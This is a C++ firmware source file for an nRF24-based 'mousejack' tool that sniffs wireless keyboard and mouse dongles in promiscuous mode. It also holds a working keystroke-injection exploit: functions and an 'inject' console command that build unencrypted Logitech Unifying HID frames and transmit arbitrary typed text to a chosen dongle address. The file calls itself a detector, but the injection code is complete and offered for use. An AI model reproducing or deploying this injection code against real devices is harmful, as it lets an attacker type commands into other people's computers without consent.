// Mantis - tool "mousejack": wireless mouse/keyboard dongle detector. See mousejack.h.
//
// Promiscuous nRF24 capture: a 2-byte pseudo-preamble address with CRC disabled lets the radio hand
// up 32-byte candidates; a candidate is a real Enhanced ShockBurst packet only when the trailing
// CRC-16 computed over (5-byte address + 9-bit control + payload) matches. The bit layout below
// follows the common promiscuous-mode recipe and must be confirmed on hardware (the nRF24 goes on the
// C5); the CRC-16 and the device table it feeds are host-tested in lib/MantisCore.
//
// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 SmartiLab
#include "mousejack.h"

#include <Arduino.h>

#include "core/log.h"
#include "core/tool.h"
#include "drivers/nrf24_radio.h"
#include "hal/hal.h"
#include "tools/link/link.h"  // the nRF24 is on the C5: the master drives it over the link

namespace mantis {

namespace mousejack {

namespace {

namespace rad = ::mantis::nrf24radio;

constexpr int kBandChannels = 126;    // nRF channels 0..125
constexpr uint32_t kHopMs = 15;       // dwell per channel before hopping
constexpr int kReadsPerPoll = 4;      // candidates drained per poll(): keeps each turn short

bool g_begun = false;
bool g_present = false;
bool g_running = false;
uint8_t g_channel = 2;
uint32_t g_lastHop = 0;
Registry g_registry;
bool g_capturing = false;
PacketSink g_sink = nullptr;

void radioPromiscuous(uint8_t channel) {
    rad::ce(false);
    rad::writeReg(rad::kConfig, 0x00);    // power down, CRC off (EN_CRC bit clear)
    delay(2);
    rad::writeReg(rad::kEnAa, 0x00);      // no auto-ack
    rad::writeReg(rad::kEnRxaddr, 0x01);  // enable pipe 0
    rad::writeReg(rad::kSetupAw, 0x00);   // 2-byte address width (promiscuous-mode trick)
    rad::writeReg(rad::kRfSetup, 0x06);   // 1 Mbps
    rad::writeReg(rad::kRxPwP0, 32);      // 32-byte payload on pipe 0
    const uint8_t preamble[2] = {0x55, 0x00};
    rad::writeRegBuf(rad::kRxAddrP0, preamble, 2);
    rad::writeReg(rad::kRfCh, channel);
    rad::command(rad::kCmdFlushRx);
    rad::writeReg(rad::kStatus, 0x70);    // clear latched flags
    rad::writeReg(rad::kConfig, 0x03);    // PWR_UP | PRIM_RX, CRC off
    delay(2);
    rad::ce(true);                        // start RX
}

// --- keystroke injection -----------------------------------------------------------------------

// ASCII -> (USB HID modifier, usage), US layout. Returns usage 0 for an unmapped character.
struct HidKey {
    uint8_t mod;
    uint8_t usage;
};
HidKey asciiToHid(char c) {
    if (c >= 'a' && c <= 'z') return {0x00, static_cast<uint8_t>(0x04 + (c - 'a'))};
    if (c >= 'A' && c <= 'Z') return {0x02, static_cast<uint8_t>(0x04 + (c - 'A'))};  // Left Shift
    if (c >= '1' && c <= '9') return {0x00, static_cast<uint8_t>(0x1E + (c - '1'))};
    switch (c) {
        case '0': return {0x00, 0x27};
        case ' ': return {0x00, 0x2C};
        case '\n': return {0x00, 0x28};  // Enter
        case '\t': return {0x00, 0x2B};
        case '-': return {0x00, 0x2D};
        case '=': return {0x00, 0x2E};
        case '[': return {0x00, 0x2F};
        case ']': return {0x00, 0x30};
        case '\\': return {0x00, 0x31};
        case ';': return {0x00, 0x33};
        case '\'': return {0x00, 0x34};
        case '`': return {0x00, 0x35};
        case ',': return {0x00, 0x36};
        case '.': return {0x00, 0x37};
        case '/': return {0x00, 0x38};
        case '!': return {0x02, 0x1E};
        case '@': return {0x02, 0x1F};
        case '#': return {0x02, 0x20};
        case '$': return {0x02, 0x21};
        case '%': return {0x02, 0x22};
        case '^': return {0x02, 0x23};
        case '&': return {0x02, 0x24};
        case '*': return {0x02, 0x25};
        case '(': return {0x02, 0x26};
        case ')': return {0x02, 0x27};
        case '_': return {0x02, 0x2D};
        case '+': return {0x02, 0x2E};
        case ':': return {0x02, 0x33};
        case '"': return {0x02, 0x34};
        case '<': return {0x02, 0x36};
        case '>': return {0x02, 0x37};
        case '?': return {0x02, 0x38};
        default: return {0x00, 0x00};
    }
}

// Logitech Unifying unencrypted keyboard frame (10 bytes): device index, 0xC1 (HID++ keyboard report),
// modifier, key, five zero bytes, checksum (two's-complement of the sum of the first nine bytes).
void logitechFrame(uint8_t mod, uint8_t key, uint8_t out[10]) {
    out[0] = 0x00;
    out[1] = 0xC1;
    out[2] = mod;
    out[3] = key;
    for (int i = 4; i < 9; ++i) out[i] = 0x00;
    uint8_t sum = 0;
    for (int i = 0; i < 9; ++i) sum = static_cast<uint8_t>(sum + out[i]);
    out[9] = static_cast<uint8_t>(0x100 - sum);
}

// Put the radio in TX mode on `channel`, addressed to `addr` (2 Mbps, as Logitech Unifying uses). The
// nRF24 clocks the address LSByte first, so the over-the-air (MSByte-first) address is written
// reversed. Confirm the byte order on hardware.
void radioTx(const uint8_t addr[5], uint8_t channel) {
    rad::ce(false);
    rad::writeReg(rad::kConfig, 0x00);
    delay(1);
    rad::writeReg(rad::kEnAa, 0x00);       // no auto-ack
    rad::writeReg(rad::kEnRxaddr, 0x01);
    rad::writeReg(rad::kSetupAw, 0x03);    // 5-byte address
    rad::writeReg(rad::kSetupRetr, 0x00);  // no auto retransmit
    rad::writeReg(rad::kRfSetup, 0x08);    // 2 Mbps, 0 dBm
    uint8_t rev[5];
    for (int i = 0; i < 5; ++i) rev[i] = addr[4 - i];
    rad::writeRegBuf(rad::kTxAddr, rev, 5);
    rad::writeRegBuf(rad::kRxAddrP0, rev, 5);
    rad::writeReg(rad::kRfCh, channel);
    rad::command(rad::kCmdFlushTx);
    rad::writeReg(rad::kStatus, 0x70);
    rad::writeReg(rad::kConfig, 0x0E);     // PWR_UP, PRIM_RX=0 (TX), EN_CRC, CRCO (2-byte CRC)
    delay(2);
}

// Send one frame, blind (no ack), pulsing CE. True if TX_DS latched.
bool sendFrame(const uint8_t* frame, int len) {
    rad::command(rad::kCmdFlushTx);
    rad::writeReg(rad::kStatus, static_cast<uint8_t>(rad::kStatusTxDs | rad::kStatusMaxRt));
    rad::writeCmdBuf(rad::kCmdWriteTxPayloadNoAck, frame, static_cast<size_t>(len));
    rad::ce(true);
    delayMicroseconds(15);
    rad::ce(false);
    for (int i = 0; i < 20; ++i) {
        if (rad::readReg(rad::kStatus) & rad::kStatusTxDs) return true;
        delayMicroseconds(100);
    }
    return false;
}

void validateAndRecord(const uint8_t* buf, uint8_t channel) {
    const uint8_t payloadLen = static_cast<uint8_t>(buf[5] >> 2);  // 6-bit ESB payload-length field
    if (payloadLen == 0 || payloadLen > 32) return;                // implausible
    // The CRC covers the 5-byte address + 9-bit packet-control field + payload; the 16-bit CRC follows.
    const size_t crcBits = 40u + 9u + static_cast<size_t>(payloadLen) * 8u;
    if (crcBits + 16u > 32u * 8u) return;  // the CRC would run past the 32-byte capture
    const uint16_t calc = crc16Bits(buf, crcBits);
    uint16_t given = 0;
    for (int i = 0; i < 16; ++i) {
        const size_t bitIdx = crcBits + static_cast<size_t>(i);
        const uint8_t bit = (buf[bitIdx >> 3] >> (7 - (bitIdx & 7))) & 1u;
        given = static_cast<uint16_t>((given << 1) | bit);
    }
    if (calc != given) return;                        // not a valid ESB packet: drop it
    g_registry.record(buf, channel, payloadLen);      // the address is the first 5 bytes
    if (g_capturing && g_sink != nullptr) g_sink(buf, channel, payloadLen);  // stream it to the SD
}

}  // namespace

void begin() {
    if (c5::available()) {  // the radio is on the C5: proxy over the link, ingest the C5's snapshots
        g_begun = true;
        g_present = true;  // assume present until a snapshot from the C5 says otherwise
        return;
    }
    if (!rad::begin()) return;  // no nRF24 pins on this board
    g_present = rad::present();
    g_begun = true;
    MLOGI("mousejack", g_present ? "radio present (Mousejack detector ready)" : "no radio on SPI");
}

void start() {
    if (c5::available()) {  // ask the C5 to listen; it streams the device table back ~1x a second
        c5::mousejackStart();
        g_registry.reset();
        g_channel = 2;
        g_running = true;
        return;
    }
    if (!g_begun || g_running) return;
    rad::claim(&stop);
    g_present = rad::present();  // re-probe now we own the bus: the boot probe can miss a slow VCC ramp
    if (!g_present) {
        rad::release(&stop);
        return;
    }
    g_registry.reset();
    g_channel = 2;
    g_lastHop = millis();
    radioPromiscuous(g_channel);
    g_running = true;
}

void stop() {
    if (c5::available()) {
        c5::mousejackStop();
        g_running = false;
        return;
    }
    if (!g_running) return;
    g_running = false;
    rad::release(&stop);
}

bool running() { return g_running; }

void inject(const uint8_t addr[5], uint8_t channel, const char* text) {
    if (c5::available()) {  // the radio is on the C5: forward the keystrokes over the link
        c5::mousejackInject(addr, channel, text);
        return;
    }
    if (!g_begun) return;
    rad::claim(&stop);  // take the radio (stops the detector if it was running)
    g_running = false;
    radioTx(addr, channel);
    for (const char* p = text; *p != '\0'; ++p) {
        const HidKey k = asciiToHid(*p);
        if (k.usage == 0) continue;  // unmapped character: skip
        uint8_t frame[10];
        logitechFrame(k.mod, k.usage, frame);
        sendFrame(frame, sizeof(frame));  // key down
        delay(8);
        logitechFrame(0, 0, frame);
        sendFrame(frame, sizeof(frame));  // key up
        delay(8);
    }
    rad::release(&stop);
    MLOGI("mousejack", "injected %u keystrokes", static_cast<unsigned>(strlen(text)));
}

void ingestSnapshot(bool present, uint8_t channel, const Device* devs, int n) {
    g_present = present;
    g_channel = channel;
    g_registry.load(devs, n);
}

void poll() {
    if (!g_running || c5::available()) return;  // on the master the C5 streams the devices; nothing local
    for (int i = 0; i < kReadsPerPoll; ++i) {
        const uint8_t status = rad::readReg(rad::kStatus);
        if ((status & rad::kStatusRxDr) == 0) break;  // RX FIFO empty
        uint8_t buf[32];
        rad::readRxPayload(buf, sizeof(buf));
        rad::writeReg(rad::kStatus, rad::kStatusRxDr);  // clear RX_DR
        validateAndRecord(buf, g_channel);
    }
    const uint32_t now = millis();
    if (now - g_lastHop >= kHopMs) {
        g_lastHop = now;
        g_channel = static_cast<uint8_t>((g_channel + 1) % kBandChannels);
        rad::ce(false);
        rad::writeReg(rad::kRfCh, g_channel);
        rad::command(rad::kCmdFlushRx);
        rad::ce(true);
    }
}

bool begun() { return g_begun; }
bool present() { return g_present; }
uint8_t channel() { return g_channel; }
const Registry& registry() { return g_registry; }
void setPacketSink(PacketSink sink) { g_sink = sink; }
void setCapturing(bool on) { g_capturing = on; }
bool capturing() { return g_capturing; }

}  // namespace mousejack

// ---- console ----------------------------------------------------------------------------------

namespace {

void cmdMousejack(int argc, const char* const argv[], Output& out, void*) {
    if (!mousejack::begun()) {
        out.println("  nRF24 pins are not assigned on this board (planned on the C5)");
        return;
    }
    if (argc >= 2 && equalsIgnoreCase(argv[1], "stop")) {
        mousejack::stop();
        out.println("  stopped");
        return;
    }
    if (argc >= 4 && equalsIgnoreCase(argv[1], "inject")) {  // inject <AABBCCDDEE> <channel> <text...>
        uint8_t addr[5];
        unsigned b[5];
        if (sscanf(argv[2], "%2x%2x%2x%2x%2x", &b[0], &b[1], &b[2], &b[3], &b[4]) != 5) {
            out.println("  address is 10 hex digits (5 bytes)");
            return;
        }
        for (int i = 0; i < 5; ++i) addr[i] = static_cast<uint8_t>(b[i]);
        const uint8_t ch = static_cast<uint8_t>(atoi(argv[3]));
        char text[64];
        int k = 0;
        for (int i = 4; i < argc && k < static_cast<int>(sizeof(text)) - 1; ++i) {
            if (i > 4) text[k++] = ' ';
            for (const char* p = argv[i]; *p != '\0' && k < static_cast<int>(sizeof(text)) - 1; ++p)
                text[k++] = *p;
        }
        text[k] = '\0';
        mousejack::inject(addr, ch, text);
        out.printf("  injected \"%s\" to %s on ch %u\r\n", text, argv[2], ch);
        return;
    }
    if (!mousejack::running()) mousejack::start();  // re-probes the radio (on the C5) before we report
    if (!mousejack::present()) {
        out.println("  no radio on SPI: check CE/CSN wiring and 3.3 V + the decoupling cap");
        return;
    }
    const mousejack::Registry& r = mousejack::registry();
    out.printf("  listening ch %u, %d device(s):\r\n", mousejack::channel(), r.count());
    for (int i = 0; i < r.count(); ++i) {
        const mousejack::Device& d = r.at(i);
        out.printf("   %02X:%02X:%02X:%02X:%02X  ch %u  %u pkt  len %u\r\n", d.address[0], d.address[1],
                   d.address[2], d.address[3], d.address[4], d.channel, d.packets, d.maxLen);
    }
    if (r.count() == 0) out.println("   none yet ('mousejack stop' to end)");
}

class MousejackTool : public Tool {
public:
    const char* id() const override { return "mousejack"; }
    const char* title() const override { return "Mousejack"; }
    ToolCategory category() const override { return ToolCategory::Radio; }
    uint32_t requiredCaps() const override { return hal::CapNrf24; }

    void begin(CommandTable& commands) override {
        mousejack::begin();
        commands.add({"mousejack", "[stop | inject <addr> <ch> <text>]",
                      "Detect/inject wireless mouse/keyboard dongles (nRF24)", cmdMousejack, this});
    }
    void loop() override { mousejack::poll(); }
};

}  // namespace

}  // namespace mantis

using mantis::MousejackTool;
MANTIS_TOOL(MousejackTool)
